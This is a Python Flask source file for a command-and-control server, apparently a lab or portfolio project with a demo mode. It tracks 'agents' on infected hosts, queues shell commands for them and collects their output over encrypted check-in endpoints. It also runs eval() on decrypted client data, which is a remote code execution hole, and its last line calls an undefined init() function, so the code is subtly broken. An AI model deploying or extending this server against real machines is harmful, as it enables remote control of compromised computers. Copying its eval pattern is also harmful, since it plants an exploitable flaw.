import os
from flask import Flask, request, jsonify, render_template, redirect, url_for
import sqlite3, datetime
from crypto_helper import encrypt, decrypt

app = Flask(__name__)

DEMO_MODE = os.environ.get("DEMO_MODE", "false").lower() == "true"

def init_db():
    conn = sqlite3.connect('c2.db')
    conn.execute('''CREATE TABLE IF NOT EXISTS agents
        (id TEXT PRIMARY KEY, hostname TEXT, ip TEXT, last_seen TEXT)''')
    conn.execute('''CREATE TABLE IF NOT EXISTS tasks
        (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_id TEXT,
         command TEXT, status TEXT DEFAULT 'pending', output TEXT)''')
    conn.commit()
    conn.close()
    if DEMO_MODE:
        seed_demo_data()

def seed_demo_data():
    conn = sqlite3.connect('c2.db')
    conn.execute("DELETE FROM agents")
    conn.execute("DELETE FROM tasks")
    now = datetime.datetime.now().isoformat()
    conn.execute("INSERT INTO agents VALUES ('agent-001','WIN10-LAB','192.168.56.104',?)", (now,))
    conn.execute("INSERT INTO agents VALUES ('agent-002','WIN10-SERVER','192.168.56.105',?)", (now,))
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-001','whoami','completed','vuln\\win10')")
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-001','cmd.exe /c ipconfig','completed','IPv4 Address: 192.168.56.104')")
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-002','whoami','pending',NULL)")
    conn.commit()
    conn.close()

@app.route('/')
def dashboard():
    init_db()  # ensure tables exist for Gunicorn/Render
    conn = sqlite3.connect('c2.db')
    agents = conn.execute("SELECT * FROM agents").fetchall()
    tasks = conn.execute("SELECT * FROM tasks ORDER BY id DESC LIMIT 20").fetchall()
    conn.close()
    return render_template('index.html', agents=agents, tasks=tasks, demo_mode=DEMO_MODE)
@app.route('/queue', methods=['POST'])
def queue_task():
    if DEMO_MODE:
        return redirect(url_for('dashboard'))
    agent_id = request.form.get('agent_id')
    command = request.form.get('command')
    if agent_id and command:
        conn = sqlite3.connect('c2.db')
        conn.execute("INSERT INTO tasks (agent_id, command) VALUES (?, ?)", (agent_id, command))
        conn.commit()
        conn.close()
    return redirect(url_for('dashboard'))

@app.route('/api/checkin', methods=['POST'])
def checkin():
    if DEMO_MODE: return "Demo", 403
    encrypted_data = request.data.decode('utf-8')
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json)
        conn = sqlite3.connect('c2.db')
        conn.execute('INSERT OR REPLACE INTO agents VALUES (?,?,?,?)',
            (data['id'], data['hostname'], request.remote_addr,
             datetime.datetime.now().isoformat()))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception:
        return "Error", 400

@app.route('/api/task/<agent_id>', methods=['GET'])
def get_task(agent_id):
    if DEMO_MODE: return "Demo", 403
    conn = sqlite3.connect('c2.db')
    row = conn.execute(
        "SELECT id, command FROM tasks WHERE agent_id=? AND status='pending' LIMIT 1",
        (agent_id,)).fetchone()
    if row:
        conn.execute("UPDATE tasks SET status='sent' WHERE id=?", (row[0],))
        conn.commit()
        conn.close()
        payload = f'{{"task_id": {row[0]}, "command": "{row[1]}"}}'
        return encrypt(payload)
    conn.close()
    return encrypt('{"task_id": null}')

@app.route('/api/result', methods=['POST'])
def result():
    if DEMO_MODE: return "Demo", 403
    encrypted_data = request.data.decode('utf-8')
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json)
        conn = sqlite3.connect('c2.db')
        conn.execute("UPDATE tasks SET status='completed', output=? WHERE id=?",
            (data['output'], data['task_id']))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception:
        return "Error", 400

if __name__ == '__main__':
    port = init(os.environ.get("PORT",5000))
    app.run(host='0.0.0.0', port=port)
